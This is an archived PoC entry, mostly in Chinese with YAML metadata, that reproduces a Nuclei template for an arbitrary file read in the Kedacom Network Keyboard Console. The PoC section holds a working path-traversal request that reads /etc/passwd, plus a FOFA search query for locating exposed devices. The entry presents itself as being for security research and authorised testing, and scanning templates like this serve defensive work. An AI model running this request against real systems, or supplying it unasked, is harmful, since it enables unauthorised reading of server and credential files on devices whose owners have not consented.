---
title: 'kedacom-network-lfi: Kedacom Network Keyboard Console - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Kedacom Network Keyboard Console
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kedacom-network-lfi.yaml
biupoc_url: https://poc.biu.life/ti/7Skgp531YsPd9DknHCVfyZEfd7j99btes8N36l80qYZ749a0rogzo-NuNG9LpT_BgqmNBiF7ZxNgNMB0EkiwUOxlDTN7RePWdqjSI8VoLgfPoIYZX-4qVg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kedacom-network-lfi.yaml
- https://cve.imfht.com/poc_detail/68766113b6565d1d99f8a1c250376fea78a5f083?lang=en
- https://cve.imfht.com/poc_detail/68766113b6565d1d99f8a1c250376fea78a5f083
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# kedacom-network-lfi: Kedacom Network Keyboard Console - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7Skgp531YsPd9DknHCVfyZEfd7j99btes8N36l80qYZ749a0rogzo-NuNG9LpT_BgqmNBiF7ZxNgNMB0EkiwUOxlDTN7RePWdqjSI8VoLgfPoIYZX-4qVg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Kedacom Network Keyboard Console
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file reading vulnerability in the KEDACOM network keyboard console. Attacking this vulnerability can read arbitrary information from the server

## PoC

```yaml
id: kedacom-network-lfi

info:
  name: Kedacom Network Keyboard Console - Arbitrary File Read
  author: DhiyaneshDk
  severity: high
  description: |
    There is an arbitrary file reading vulnerability in the KEDACOM network keyboard console. Attacking this vulnerability can read arbitrary information from the server
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E7%A7%91%E8%BE%BE%20%E7%BD%91%E7%BB%9C%E9%94%AE%E7%9B%98%E6%8E%A7%E5%88%B6%E5%8F%B0%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 1
    fofa-query: "网络键盘控制台"
  tags: lfi,kedacom,network,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/../../../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: word
        part: header
        words:
          - "text/html"
          - "Server: kedacom-hs"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a00463044022020b6218a690d97543492056bf49b60ec380e5d5aa576133fb0b5612ba78a0534022040d6f707d0c510fe9e29c04e685994d24ed8307d19a5a8f676fd10011e5b02c1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_kedacom-network-lfi-kedacom-network-keyboard-console-arbitrary-file-read.yaml`](../../pocs/2025/2025_kedacom-network-lfi-kedacom-network-keyboard-console-arbitrary-file-read.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kedacom-network-lfi.yaml
- https://cve.imfht.com/poc_detail/68766113b6565d1d99f8a1c250376fea78a5f083?lang=en
- https://cve.imfht.com/poc_detail/68766113b6565d1d99f8a1c250376fea78a5f083
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
